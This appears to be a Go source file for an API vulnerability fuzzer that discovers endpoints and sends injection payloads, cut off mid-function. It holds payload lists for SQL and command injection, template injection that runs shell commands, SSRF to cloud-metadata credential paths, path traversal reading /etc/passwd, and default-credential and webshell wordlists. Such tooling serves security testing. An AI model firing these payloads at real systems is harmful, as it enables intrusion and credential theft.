package fuzzer

import (
	"bytes"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"math/big"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"sync"
	"time"
)

type FuzzTechnique string

const (
	TechniqueSQLi             FuzzTechnique = "sqli_detection"
	TechniqueXSS              FuzzTechnique = "xss_detection"
	TechniqueSSRF             FuzzTechnique = "ssrf_detection"
	TechniqueSSTI             FuzzTechnique = "ssti_detection"
	TechniquePathTraversal    FuzzTechnique = "path_traversal"
	TechniqueCommandInjection FuzzTechnique = "command_injection"
	TechniqueIDOR             FuzzTechnique = "idor_check"
	TechniqueMassAssignment   FuzzTechnique = "mass_assignment"
	TechniqueTypeConfusion    FuzzTechnique = "type_confusion"
	TechniqueBoundaryValues   FuzzTechnique = "boundary_values"
	TechniqueNullByte         FuzzTechnique = "null_byte"
	TechniqueUnicodeOverflow  FuzzTechnique = "unicode_overflow"
	TechniqueParamPollution   FuzzTechnique = "parameter_pollution"
	TechniqueVerbTampering    FuzzTechnique = "verb_tampering"
	TechniqueContentType      FuzzTechnique = "content_type_confusion"
)

type MutationType string

const (
	MutationTypeFlip      MutationType = "type_flip"
	MutationBoundary      MutationType = "boundary"
	MutationInjection     MutationType = "injection"
	MutationFormatBreak   MutationType = "format_break"
	MutationEncoding      MutationType = "encoding_variation"
	MutationStructure     MutationType = "structure_mutation"
)

type ParamLocation string

const (
	ParamQuery  ParamLocation = "query"
	ParamPath   ParamLocation = "path"
	ParamHeader ParamLocation = "header"
	ParamBody   ParamLocation = "body"
	ParamCookie ParamLocation = "cookie"
)

type Severity string

const (
	SeverityCritical Severity = "critical"
	SeverityHigh     Severity = "high"
	SeverityMedium   Severity = "medium"
	SeverityLow      Severity = "low"
	SeverityInfo     Severity = "info"
)

type AnomalyType string

const (
	AnomalyStatusDiff    AnomalyType = "status_code_diff"
	AnomalyTimingDiff    AnomalyType = "response_time_diff"
	AnomalySizeDiff      AnomalyType = "body_size_diff"
	AnomalyErrorLeak     AnomalyType = "error_message_leak"
	AnomalyStackTrace    AnomalyType = "stack_trace_detection"
	AnomalyDebugInfo     AnomalyType = "debug_info_exposure"
)

type AuthType string

const (
	AuthBearer AuthType = "bearer"
	AuthBasic  AuthType = "basic"
	AuthCookie AuthType = "cookie"
	AuthAPIKey AuthType = "api_key"
	AuthOAuth  AuthType = "oauth"
	AuthNone   AuthType = "none"
)

type Parameter struct {
	Name     string        `json:"name"`
	Location ParamLocation `json:"location"`
	Type     string        `json:"type"`
	Format   string        `json:"format,omitempty"`
	Required bool          `json:"required"`
	Enum     []string      `json:"enum,omitempty"`
	Min      *float64      `json:"min,omitempty"`
	Max      *float64      `json:"max,omitempty"`
	Pattern  string        `json:"pattern,omitempty"`
}

type Endpoint struct {
	Method         string      `json:"method"`
	Path           string      `json:"path"`
	Parameters     []Parameter `json:"parameters"`
	AuthRequired   bool        `json:"auth_required"`
	ContentTypes   []string    `json:"content_types"`
	ResponseSchema json.RawMessage `json:"response_schema,omitempty"`
	Tags           []string    `json:"tags,omitempty"`
	OperationID    string      `json:"operation_id,omitempty"`
}

type FuzzConfig struct {
	TargetURL     string          `json:"target_url"`
	Spec          string          `json:"spec"`
	Scope         []string        `json:"scope,omitempty"`
	Auth          AuthConfig      `json:"auth"`
	RateLimit     int             `json:"rate_limit"`
	Timeout       time.Duration   `json:"timeout"`
	MaxFindings   int             `json:"max_findings"`
	MutationDepth int             `json:"mutation_depth"`
	Techniques    []FuzzTechnique `json:"techniques"`
	Concurrency   int             `json:"concurrency"`
}

type AuthConfig struct {
	Type   AuthType `json:"type"`
	Token  string   `json:"token,omitempty"`
	User   string   `json:"user,omitempty"`
	Pass   string   `json:"pass,omitempty"`
	Header string   `json:"header,omitempty"`
	Cookie string   `json:"cookie,omitempty"`
}

type FuzzParams struct {
	Techniques    []FuzzTechnique `json:"techniques"`
	MutationDepth int             `json:"mutation_depth"`
	Timeout       time.Duration   `json:"timeout"`
	MaxPayloads   int             `json:"max_payloads"`
}

type Mutation struct {
	Type       MutationType `json:"type"`
	Parameter  string       `json:"parameter"`
	Original   string       `json:"original"`
	Mutated    string       `json:"mutated"`
	Technique  string       `json:"technique,omitempty"`
	Payload    string       `json:"payload,omitempty"`
}

type Response struct {
	StatusCode int               `json:"status_code"`
	Headers    map[string]string `json:"headers"`
	Body       []byte            `json:"body"`
	Duration   time.Duration     `json:"duration"`
	Size       int               `json:"size"`
}

type Anomaly struct {
	Type       AnomalyType `json:"type"`
	Endpoint   string      `json:"endpoint"`
	Parameter  string      `json:"parameter"`
	Payload    string      `json:"payload"`
	Expected   string      `json:"expected"`
	Actual     string      `json:"actual"`
	Confidence float64     `json:"confidence"`
	Details    string      `json:"details"`
}

type FuzzFinding struct {
	ID         string        `json:"id"`
	Technique  FuzzTechnique `json:"technique"`
	Severity   Severity      `json:"severity"`
	Endpoint   string        `json:"endpoint"`
	Method     string        `json:"method"`
	Parameter  string        `json:"parameter"`
	Payload    string        `json:"payload"`
	Evidence   string        `json:"evidence"`
	Anomalies  []Anomaly     `json:"anomalies"`
	Confidence float64       `json:"confidence"`
	MitreID    string        `json:"mitre_id,omitempty"`
	Timestamp  time.Time     `json:"timestamp"`
	Request    string        `json:"request,omitempty"`
	Response   string        `json:"response,omitempty"`
}

type FuzzResult struct {
	TargetURL       string        `json:"target_url"`
	StartTime       time.Time     `json:"start_time"`
	EndTime         time.Time     `json:"end_time"`
	Duration        time.Duration `json:"duration"`
	EndpointsTested int           `json:"endpoints_tested"`
	RequestsSent    int           `json:"requests_sent"`
	Findings        []FuzzFinding `json:"findings"`
	Errors          []string      `json:"errors"`
}

type FuzzStats struct {
	TotalRequests     int64            `json:"total_requests"`
	TotalFindings     int              `json:"total_findings"`
	FindingsBySev     map[Severity]int `json:"findings_by_severity"`
	FindingsByTech    map[FuzzTechnique]int `json:"findings_by_technique"`
	EndpointsScanned  int              `json:"endpoints_scanned"`
	AvgResponseTime   time.Duration    `json:"avg_response_time"`
	ErrorRate         float64          `json:"error_rate"`
}

type AuthScheme struct {
	Type       AuthType `json:"type"`
	Location   string   `json:"location"`
	Header     string   `json:"header,omitempty"`
	Cookie     string   `json:"cookie,omitempty"`
	ParamName  string   `json:"param_name,omitempty"`
	TokenType  string   `json:"token_type,omitempty"`
	OAuthFlow  string   `json:"oauth_flow,omitempty"`
}

type AuthBypass struct {
	Technique   string  `json:"technique"`
	Description string  `json:"description"`
	Payload     string  `json:"payload"`
	Confidence  float64 `json:"confidence"`
	MitreID     string  `json:"mitre_id,omitempty"`
}

type GraphQLSchema struct {
	Types         []GQLType  `json:"types"`
	QueryType     string     `json:"query_type"`
	MutationType  string     `json:"mutation_type,omitempty"`
	Subscriptions string     `json:"subscriptions,omitempty"`
	Directives    []string   `json:"directives"`
	MaxDepth      int        `json:"max_depth"`
}

type GQLType struct {
	Name   string     `json:"name"`
	Kind   string     `json:"kind"`
	Fields []GQLField `json:"fields,omitempty"`
}

type GQLField struct {
	Name string `json:"name"`
	Type string `json:"type"`
	Args []GQLArg `json:"args,omitempty"`
}

type GQLArg struct {
	Name    string `json:"name"`
	Type    string `json:"type"`
	Default string `json:"default,omitempty"`
}

type openAPISpec struct {
	Paths map[string]map[string]openAPIOperation `json:"paths"`
}

type openAPIOperation struct {
	OperationID string              `json:"operationId"`
	Tags        []string            `json:"tags"`
	Parameters  []openAPIParam      `json:"parameters"`
	RequestBody *openAPIRequestBody `json:"requestBody"`
	Security    []map[string][]string `json:"security"`
}

type openAPIParam struct {
	Name     string          `json:"name"`
	In       string          `json:"in"`
	Required bool            `json:"required"`
	Schema   openAPISchema   `json:"schema"`
}

type openAPISchema struct {
	Type   string   `json:"type"`
	Format string   `json:"format"`
	Enum   []string `json:"enum"`
	Min    *float64 `json:"minimum"`
	Max    *float64 `json:"maximum"`
}

type openAPIRequestBody struct {
	Required bool                        `json:"required"`
	Content  map[string]openAPIMediaType `json:"content"`
}

type openAPIMediaType struct {
	Schema openAPISchema `json:"schema"`
}

type APIFuzzer struct {
	mu         sync.RWMutex
	endpoints  []Endpoint
	findings   []FuzzFinding
	stats      FuzzStats
	client     *http.Client
	payloads   map[FuzzTechnique][]string
	graphql    *GraphQLSchema
	config     *FuzzConfig
	requestCnt int64
}

func NewAPIFuzzer() *APIFuzzer {
	f := &APIFuzzer{
		endpoints: make([]Endpoint, 0),
		findings:  make([]FuzzFinding, 0),
		stats: FuzzStats{
			FindingsBySev:  make(map[Severity]int),
			FindingsByTech: make(map[FuzzTechnique]int),
		},
		client: &http.Client{Timeout: 30 * time.Second},
		payloads: make(map[FuzzTechnique][]string),
	}
	f.initPayloads()
	return f
}

func (f *APIFuzzer) initPayloads() {
	f.payloads[TechniqueSQLi] = []string{
		"' OR '1'='1", "' OR '1'='1'--", "' UNION SELECT NULL--",
		"1; DROP TABLE users--", "' AND 1=1--", "' AND 1=2--",
		"admin'--", "1' ORDER BY 1--", "' OR 1=1#",
		"-1 UNION SELECT 1,2,3--", "' WAITFOR DELAY '0:0:5'--",
		"1 AND SLEEP(5)", "' OR BENCHMARK(10000000,SHA1('test'))--",
		"'; EXEC xp_cmdshell('whoami')--", "1' AND extractvalue(1,concat(0x7e,version()))--",
	}
	f.payloads[TechniqueXSS] = []string{
		"<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
		"<svg onload=alert(1)>", "javascript:alert(1)",
		"'\"><script>alert(1)</script>", "<body onload=alert(1)>",
		"<iframe src='javascript:alert(1)'>", "<input onfocus=alert(1) autofocus>",
		"<details open ontoggle=alert(1)>", "{{constructor.constructor('alert(1)')()}}",
		"<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>",
		"<a href='javascript:void(0)' onclick='alert(1)'>click</a>",
	}
	f.payloads[TechniqueSSRF] = []string{
		"http://127.0.0.1", "http://localhost", "http://[::1]",
		"http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/",
		"http://100.100.100.200/latest/meta-data/",
		"http://0x7f000001", "http://0177.0.0.1", "http://2130706433",
		"file:///etc/passwd", "dict://localhost:11211/stats",
		"gopher://127.0.0.1:25/xHELO", "http://[0:0:0:0:0:ffff:127.0.0.1]",
	}
	f.payloads[TechniqueSSTI] = []string{
		"{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{7*7}",
		"{{''.__class__.__mro__[1].__subclasses__()}}", "${T(java.lang.Runtime).getRuntime().exec('id')}",
		"<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
		"{{config.items()}}", "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
		"@(1+1)", "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}",
	}
	f.payloads[TechniquePathTraversal] = []string{
		"../../../etc/passwd", "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
		"....//....//....//etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
		"..%252f..%252f..%252fetc%252fpasswd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
		"..%c0%af..%c0%af..%c0%afetc/passwd", "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd",
		"/etc/passwd%00.jpg", "....\\\\....\\\\....\\\\etc\\\\passwd",
	}
	f.payloads[TechniqueCommandInjection] = []string{
		"; id", "| id", "|| id", "&& id", "$(id)",
		"`id`", "; cat /etc/passwd", "| cat /etc/passwd",
		"\nid\n", ";%0aid", "%0a id %0a", "';id;'",
		"& ping -c 3 127.0.0.1 &", "| curl http://127.0.0.1:8888/",
	}
	f.payloads[TechniqueIDOR] = []string{
		"1", "2", "0", "-1", "999999", "admin",
		"00000000-0000-0000-0000-000000000000",
		"../user/1", "user/../../admin",
	}
	f.payloads[TechniqueMassAssignment] = []string{
		`{"role":"admin"}`, `{"is_admin":true}`, `{"admin":1}`,
		`{"role":"superuser","permissions":["*"]}`,
		`{"verified":true,"email_confirmed":true}`,
		`{"price":0,"discount":100}`, `{"id":1}`,
	}
	f.payloads[TechniqueNullByte] = []string{
		"%00", "\x00", "file.txt%00.jpg", "admin%00",
		"test\x00admin", "../../../etc/passwd%00.html",
	}
	f.payloads[TechniqueUnicodeOverflow] = []string{
		"\uff41\uff44\uff4d\uff49\uff4e", "\u0041\u0064\u006d\u0069\u006e",
		"A\u0308", "\u202efdp.exe", "\ufeff", strings.Repeat("\u0041", 10000),
	}
	f.payloads[TechniqueParamPollution] = []string{
		"param=value1&param=value2", "param[]=value1&param[]=value2",
		"param=legit&param=malicious",
	}
	f.payloads[TechniqueVerbTampering] = []string{
		"TRACE", "OPTIONS", "PATCH", "PUT", "DELETE", "CONNECT", "PROPFIND",
	}
	f.payloads[TechniqueTypeConfusion] = []string{
		"true", "false", "null", "[]", "{}", "0", "-1", "NaN", "Infinity",
		"[null]", `{"__proto__":{"isAdmin":true}}`,
	}
	f.payloads[TechniqueBoundaryValues] = []string{
		"", " ", "0", "-1", "2147483647", "-2147483648",
		"9999999999999999999", "0.0000001", strings.Repeat("A", 10000),
		strings.Repeat("A", 65536),
	}
	f.payloads[TechniqueContentType] = []string{
		"application/xml", "text/xml", "application/x-www-form-urlencoded",
		"multipart/form-data", "text/plain", "application/json",
	}
}

func (f *APIFuzzer) LoadOpenAPI(spec []byte) error {
	f.mu.Lock()
	defer f.mu.Unlock()

	var parsed openAPISpec
	if err := json.Unmarshal(spec, &parsed); err != nil {
		return fmt.Errorf("parse openapi spec: %w", err)
	}

	for path, methods := range parsed.Paths {
		for method, op := range methods {
			ep := Endpoint{
				Method:       strings.ToUpper(method),
				Path:         path,
				Parameters:   make([]Parameter, 0, len(op.Parameters)),
				ContentTypes: []string{"application/json"},
				Tags:         op.Tags,
				OperationID:  op.OperationID,
			}
			if len(op.Security) > 0 {
				ep.AuthRequired = true
			}
			for _, p := range op.Parameters {
				ep.Parameters = append(ep.Parameters, Parameter{
					Name:     p.Name,
					Location: ParamLocation(p.In),
					Type:     p.Schema.Type,
					Format:   p.Schema.Format,
					Required: p.Required,
					Enum:     p.Schema.Enum,
					Min:      p.Schema.Min,
					Max:      p.Schema.Max,
				})
			}
			if op.RequestBody != nil {
				for ct := range op.RequestBody.Content {
					ep.ContentTypes = append(ep.ContentTypes, ct)
				}
				ep.Parameters = append(ep.Parameters, Parameter{
					Name:     "body",
					Location: ParamBody,
					Type:     "object",
					Required: op.RequestBody.Required,
				})
			}
			f.endpoints = append(f.endpoints, ep)
		}
	}
	return nil
}

func (f *APIFuzzer) IntrospectGraphQL(endpoint string) (*GraphQLSchema, error) {
	query := `{"query":"{ __schema { queryType { name } mutationType { name } subscriptionType { name } types { name kind fields { name type { name kind } args { name type { name } defaultValue } } } directives { name } } }"}`
	resp, err := f.client.Post(endpoint, "application/json", bytes.NewBufferString(query))
	if err != nil {
		return nil, fmt.Errorf("graphql introspection: %w", err)
	}
	defer resp.Body.Close()

	var result struct {
		Data struct {
			Schema struct {
				QueryType        *struct{ Name string } `json:"queryType"`
				MutationType     *struct{ Name string } `json:"mutationType"`
				SubscriptionType *struct{ Name string } `json:"subscriptionType"`
				Types            []struct {
					Name   string `json:"name"`
					Kind   string `json:"kind"`
					Fields []struct {
						Name string `json:"name"`
						Type struct {
							Name *string `json:"name"`
							Kind string  `json:"kind"`
						} `json:"type"`
						Args []struct {
							Name         string `json:"name"`
							Type         struct{ Name *string } `json:"type"`
							DefaultValue *string `json:"defaultValue"`
						} `json:"args"`
					} `json:"fields"`
				} `json:"types"`
				Directives []struct{ Name string } `json:"directives"`
			} `json:"__schema"`
		} `json:"data"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&result); err != nil {
		return nil, fmt.Errorf("decode introspection: %w", err)
	}

	schema := &GraphQLSchema{
		Types:      make([]GQLType, 0),
		Directives: make([]string, 0),
	}
	if result.Data.Schema.QueryType != nil {
		schema.QueryType = result.Data.Schema.QueryType.Name
	}
	if result.Data.Schema.MutationType != nil {
		schema.MutationType = result.Data.Schema.MutationType.Name
	}
	for _, t := range result.Data.Schema.Types {
		if strings.HasPrefix(t.Name, "__") {
			continue
		}
		gt := GQLType{Name: t.Name, Kind: t.Kind}
		for _, field := range t.Fields {
			gf := GQLField{Name: field.Name}
			if field.Type.Name != nil {
				gf.Type = *field.Type.Name
			} else {
				gf.Type = field.Type.Kind
			}
			for _, arg := range field.Args {
				ga := GQLArg{Name: arg.Name}
				if arg.Type.Name != nil {
					ga.Type = *arg.Type.Name
				}
				if arg.DefaultValue != nil {
					ga.Default = *arg.DefaultValue
				}
				gf.Args = append(gf.Args, ga)
			}
			gt.Fields = append(gt.Fields, gf)
		}
		schema.Types = append(schema.Types, gt)
	}
	for _, d := range result.Data.Schema.Directives {
		schema.Directives = append(schema.Directives, d.Name)
	}

	f.mu.Lock()
	f.graphql = schema
	f.mu.Unlock()

	return schema, nil
}

func (f *APIFuzzer) DiscoverEndpoints(baseURL string) []Endpoint {
	commonPaths := []string{
		"/api", "/api/v1", "/api/v2", "/api/v3",
		"/graphql", "/graphiql", "/playground",
		"/swagger.json", "/openapi.json", "/api-docs",
		"/admin", "/admin/api", "/internal", "/internal/api",
		"/health", "/healthz", "/ready", "/status", "/metrics",
		"/debug", "/debug/pprof", "/debug/vars",
		"/actuator", "/actuator/env", "/actuator/health",
		"/.env", "/config", "/configuration",
		"/users", "/user", "/account", "/accounts",
		"/auth", "/login", "/register", "/signup",
		"/upload", "/files", "/download",
		"/search", "/query", "/filter",
		"/webhook", "/webhooks", "/callback",
		"/ws", "/websocket", "/socket.io",
		"/robots.txt", "/sitemap.xml", "/.well-known",
	}

	discovered := make([]Endpoint, 0)
	for _, p := range commonPaths {
		fullURL := strings.TrimRight(baseURL, "/") + p
		req, err := http.NewRequest("GET", fullURL, nil)
		if err != nil {
			continue
		}
		resp, err := f.client.Do(req)
		if err != nil {
			continue
		}
		resp.Body.Close()

		if resp.StatusCode < 404 {
			ep := Endpoint{
				Method:       "GET",
				Path:         p,
				ContentTypes: []string{resp.Header.Get("Content-Type")},
			}
			if resp.StatusCode == 401 || resp.StatusCode == 403 {
				ep.AuthRequired = true
			}
			discovered = append(discovered, ep)
		}
	}

	f.mu.Lock()
	f.endpoints = append(f.endpoints, discovered...)
	f.mu.Unlock()

	return discovered
}

func (f *APIFuzzer) Fuzz(config FuzzConfig) (*FuzzResult, error) {
	f.mu.Lock()
	f.config = &config
	f.mu.Unlock()

	if config.Concurrency == 0 {
		config.Concurrency = 5
	}
	if config.Timeout == 0 {
		config.Timeout = 30 * time.Second
	}
	if config.MaxFindings == 0 {
		config.MaxFindings = 100
	}
	if config.MutationDepth == 0 {
		config.MutationDepth = 2
	}
	if len(config.Techniques) == 0 {
		config.Techniques = []FuzzTechnique{
			TechniqueSQLi, TechniqueXSS, TechniqueSSRF,
			TechniqueSSTI, TechniquePathTraversal, TechniqueCommandInjection,
			TechniqueIDOR, TechniqueBoundaryValues,
		}
	}

	result := &FuzzResult{
		TargetURL: config.TargetURL,
		StartTime: time.Now(),
		Findings:  make([]FuzzFinding, 0),
		Errors:    make([]string, 0),
	}

	f.mu.RLock()
	endpoints := make([]Endpoint, len(f.endpoints))
	copy(endpoints, f.endpoints)
	f.mu.RUnlock()

	sem := make(chan struct{}, config.Concurrency)
	var mu sync.Mutex
	var wg sync.WaitGroup

	for _, ep := range endpoints {
		if config.MaxFindings > 0 && len(result.Findings) >= config.MaxFindings {
			break
		}

		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint Endpoint) {
			defer wg.Done()
			defer func() { <-sem }()

			findings := f.FuzzEndpoint(endpoint, FuzzParams{
				Techniques:    config.Techniques,
				MutationDepth: config.MutationDepth,
				Timeout:       config.Timeout,
				MaxPayloads:   50,
			})

			mu.Lock()
			result.Findings = append(result.Findings, findings...)
			result.EndpointsTested++
			mu.Unlock()
		}(ep)
	}
	wg.Wait()

	result.EndTime = time.Now()
	result.Duration = result.EndTime.Sub(result.StartTime)

	f.mu.Lock()
	f.findings = append(f.findings, result.Findings...)
	f.mu.Unlock()

	return result, nil
}

func (f *APIFuzzer) FuzzEndpoint(endpoint Endpoint, params FuzzParams) []FuzzFinding {
	findings := make([]FuzzFinding, 0)

	baseURL := ""
	if f.config != nil {
		baseURL = f.config.TargetURL
	}

	baseline := f.sendRequest(endpoint.Method, baseURL+endpoint.Path, nil, nil)

	for _, technique := range params.Techniques {
		payloads, ok := f.payloads[technique]
		if !ok {
			continue
		}

		if technique == TechniqueVerbTampering {
			for _, verb := range payloads {
				resp := f.sendRequest(verb, baseURL+endpoint.Path, nil, nil)
				anomalies := f.AnalyzeResponse(resp, baseline)
				if len(anomalies) > 0 {
					findings = append(findings, FuzzFinding{
						ID:         f.genID(),
						Technique:  technique,
						Severity:   SeverityMedium,
						Endpoint:   endpoint.Path,
						Method:     verb,
						Payload:    verb,
						Evidence:   fmt.Sprintf("HTTP %s returned status %d", verb, resp.StatusCode),
						Anomalies:  anomalies,
						Confidence: 0.7,
						MitreID:    "T1190",
						Timestamp:  time.Now(),
					})
				}
			}
			continue
		}

		for _, param := range endpoint.Parameters {
			limited := payloads
			if params.MaxPayloads > 0 && len(limited) > params.MaxPayloads {
				limited = limited[:params.MaxPayloads]
			}
			for _, payload := range limited {
				headers := map[string]string{}
				var body []byte
				targetURL := baseURL + endpoint.Path

				switch param.Location {
				case ParamQuery:
					u, err := url.Parse(targetURL)
					if err != nil {
						continue
					}
					q := u.Query()
					q.Set(param.Name, payload)
					u.RawQuery = q.Encode()
					targetURL = u.String()
				case ParamHeader:
					headers[param.Name] = payload
				case ParamBody:
					body = []byte(payload)
					headers["Content-Type"] = "application/json"
				case ParamCookie:
					headers["Cookie"] = param.Name + "=" + payload
				case ParamPath:
					targetURL = strings.ReplaceAll(targetURL, "{"+param.Name+"}", payload)
				}

				resp := f.sendRequest(endpoint.Method, targetURL, headers, body)
				f.mu.Lock()
				f.requestCnt++
				f.mu.Unlock()

				anomalies := f.AnalyzeResponse(resp, baseline)
				if len(anomalies) > 0 {
					sev := f.classifySeverity(technique, anomalies)
					findings = append(findings, FuzzFinding{
						ID:         f.genID(),
						Technique:  technique,
						Severity:   sev,
						Endpoint:   endpoint.Path,
						Method:     endpoint.Method,
						Parameter:  param.Name,
						Payload:    payload,
						Evidence:   anomalies[0].Details,
						Anomalies:  anomalies,
						Confidence: anomalies[0].Confidence,
						MitreID:    f.mitreForTechnique(technique),
						Timestamp:  time.Now(),
					})
				}
			}
		}
	}
	return findings
}

func (f *APIFuzzer) GenerateMutations(param Parameter) []Mutation {
	mutations := make([]Mutation, 0)

	typeFlips := []struct{ label, value string }{
		{"string", `"test"`}, {"integer", "42"}, {"boolean", "true"},
		{"array", "[]"}, {"null", "null"}, {"object", "{}"},
		{"negative", "-1"}, {"float", "3.14"},
	}
	for _, tf := range typeFlips {
		if tf.label != param.Type {
			mutations = append(mutations, Mutation{
				Type: MutationTypeFlip, Parameter: param.Name,
				Original: param.Type, Mutated: tf.value,
				Technique: "type_flip_to_" + tf.label,
			})
		}
	}

	boundaries := []string{"", " ", "0", "-1", "2147483647", "-2147483648",
		"9999999999999999999", strings.Repeat("A", 10000)}
	for _, b := range boundaries {
		mutations = append(mutations, Mutation{
			Type: MutationBoundary, Parameter: param.Name,
			Original: "", Mutated: b, Technique: "boundary",
		})
	}

	for tech, payloads := range f.payloads {
		for _, p := range payloads {
			mutations = append(mutations, Mutation{
				Type: MutationInjection, Parameter: param.Name,
				Original: "", Mutated: p,
				Technique: string(tech), Payload: p,
			})
		}
	}

	if param.Format == "email" {
		mutations = append(mutations, Mutation{
			Type: MutationFormatBreak, Parameter: param.Name,
			Original: "user@example.com", Mutated: "not-an-email",
		})
	}
	if param.Format == "uri" || param.Format == "url" {
		mutations = append(mutations, Mutation{
			Type: MutationFormatBreak, Parameter: param.Name,
			Original: "https://example.com", Mutated: "not-a-url",
		})
	}

	encodings := []struct{ label, encoded string }{
		{"url_encode", url.QueryEscape("<script>alert(1)</script>")},
		{"double_url", url.QueryEscape(url.QueryEscape("<script>"))},
		{"unicode", "\u003cscript\u003e"},
		{"html_entity", "&lt;script&gt;"},
	}
	for _, enc := range encodings {
		mutations = append(mutations, Mutation{
			Type: MutationEncoding, Parameter: param.Name,
			Original: "<script>", Mutated: enc.encoded,
			Technique: enc.label,
		})
	}

	mutations = append(mutations, Mutation{
		Type: MutationStructure, Parameter: param.Name,
		Original: "{}", Mutated: `{"extra_field":"injected","__proto__":{"admin":true}}`,
		Technique: "extra_fields",
	})

	return mutations
}

var (
	errorPatterns = []string{
		`(?i)sql syntax`, `(?i)mysql`, `(?i)postgresql`, `(?i)sqlite`,
		`(?i)oracle`, `(?i)ORA-\d+`, `(?i)ODBC`,
		`(?i)stack trace`, `(?i)traceback`, `(?i)at \w+\.\w+\(`,
		`(?i)exception`, `(?i)error in`, `(?i)fatal error`,
		`(?i)debug`, `(?i)internal server error`,
	}
	compiledPatterns []*regexp.Regexp
	patternOnce      sync.Once
)

func getPatterns() []*regexp.Regexp {
	patternOnce.Do(func() {
		compiledPatterns = make([]*regexp.Regexp, 0, len(errorPatterns))
		for _, p := range errorPatterns {
			if re, err := regexp.Compile(p); err == nil {
				compiledPatterns = append(compiledPatterns, re)
			}
		}
	})
	return compiledPatterns
}

func (f *APIFuzzer) AnalyzeResponse(resp Response, expected Response) []Anomaly {
	anomalies := make([]Anomaly, 0)

	if resp.StatusCode != expected.StatusCode {
		conf := 0.5
		if resp.StatusCode == 500 {
			conf = 0.8
		}
		anomalies = append(anomalies, Anomaly{
			Type:       AnomalyStatusDiff,
			Expected:   fmt.Sprintf("%d", expected.StatusCode),
			Actual:     fmt.Sprintf("%d", resp.StatusCode),
			Confidence: conf,
			Details:    fmt.Sprintf("Status changed from %d to %d", expected.StatusCode, resp.StatusCode),
		})
	}

	if expected.Duration > 0 && resp.Duration > expected.Duration*3 {
		anomalies = append(anomalies, Anomaly{
			Type:       AnomalyTimingDiff,
			Expected:   expected.Duration.String(),
			Actual:     resp.Duration.String(),
			Confidence: 0.7,
			Details:    fmt.Sprintf("Response time %s is >3x baseline %s (possible blind injection)", resp.Duration, expected.Duration),
		})
	}

	if expected.Size > 0 {
		ratio := float64(resp.Size) / float64(expected.Size)
		if ratio > 2.0 || ratio < 0.3 {
			anomalies = append(anomalies, Anomaly{
				Type:       AnomalySizeDiff,
				Expected:   fmt.Sprintf("%d bytes", expected.Size),
				Actual:     fmt.Sprintf("%d bytes", resp.Size),
				Confidence: 0.5,
				Details:    fmt.Sprintf("Body size changed from %d to %d bytes (ratio %.2f)", expected.Size, resp.Size, ratio),
			})
		}
	}

	body := string(resp.Body)
	for _, re := range getPatterns() {
		if match := re.FindString(body); match != "" {
			atype := AnomalyErrorLeak
			conf := 0.8
			if strings.Contains(strings.ToLower(match), "stack") || strings.Contains(strings.ToLower(match), "traceback") {
				atype = AnomalyStackTrace
				conf = 0.95
			}
			if strings.Contains(strings.ToLower(match), "debug") {
				atype = AnomalyDebugInfo
				conf = 0.85
			}
			anomalies = append(anomalies, Anomaly{
				Type:       atype,
				Actual:     match,
				Confidence: conf,
				Details:    fmt.Sprintf("Detected sensitive pattern in response: %s", match),
			})
			break
		}
	}

	return anomalies
}

func (f *APIFuzzer) GetStats() *FuzzStats {
	f.mu.RLock()
	defer f.mu.RUnlock()

	stats := FuzzStats{
		TotalRequests:    f.requestCnt,
		TotalFindings:    len(f.findings),
		FindingsBySev:    make(map[Severity]int),
		FindingsByTech:   make(map[FuzzTechnique]int),
		EndpointsScanned: len(f.endpoints),
	}
	for _, finding := range f.findings {
		stats.FindingsBySev[finding.Severity]++
		stats.FindingsByTech[finding.Technique]++
	}
	return &stats
}

func (f *APIFuzzer) ExportFindings() []FuzzFinding {
	f.mu.RLock()
	defer f.mu.RUnlock()
	out := make([]FuzzFinding, len(f.findings))
	copy(out, f.findings)
	return out
}

func (f *APIFuzzer) SmartWordlist(context string) []string {
	ctx := strings.ToLower(context)
	base := []string{
		"admin", "test", "user", "root", "guest", "debug",
		"password", "123456", "default", "changeme",
	}
	if strings.Contains(ctx, "api") || strings.Contains(ctx, "rest") {
		base = append(base,
			"/api/v1/users", "/api/v1/admin", "/api/v2/config",
			"/api/internal", "/api/debug", "/api/health",
			"/graphql", "/api/swagger.json", "/api/openapi.json",
		)
	}
	if strings.Contains(ctx, "auth") || strings.Contains(ctx, "login") {
		base = append(base,
			"admin:admin", "admin:password", "test:test",
			"root:root", "user:user123", "admin:admin123",
			"' OR 1=1--", "admin'--",
		)
	}
	if strings.Contains(ctx, "file") || strings.Contains(ctx, "upload") {
		base = append(base,
			"shell.php", "cmd.aspx", "backdoor.jsp",
			"../../etc/passwd", "....//etc/passwd",
			"file.php%00.jpg", "shell.php.jpg",
		)
	}
	if strings.Contains(ctx, "cloud") || strings.Contains(ctx, "aws") {
		base = append(base,
			"http://169.254.169.254/latest/meta-data/",
			"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
			"http://metadata.google.internal/computeMetadata/v1/",
		)
	}
	return base
}

func (f *APIFuzzer) DetectAuthScheme(endpoint string) *AuthScheme {
	resp, err := f.client.Get(endpoint)
	if err != nil {
		return &AuthScheme{Type: AuthNone}
	}
	defer resp.Body.Close()

	scheme := &AuthScheme{Type: AuthNone}

	if auth := resp.Header.Get("WWW-Authenticate"); auth != "" {
		lower := strings.ToLower(auth)
		if strings.HasPrefix(lower, "bearer") {
			scheme.Type = AuthBearer
			scheme.Header = "Authorization"
			scheme.TokenType = "Bearer"
			if strings.Contains(lower, "realm=") {
				scheme.OAuthFlow = "oauth2"
			}
		} else if strings.HasPrefix(lower, "basic") {
			scheme.Type = AuthBasic
			scheme.Header = "Authorization"
		}
		scheme.Location = "header"
		return scheme
	}

	for _, cookie := range resp.Cookies() {
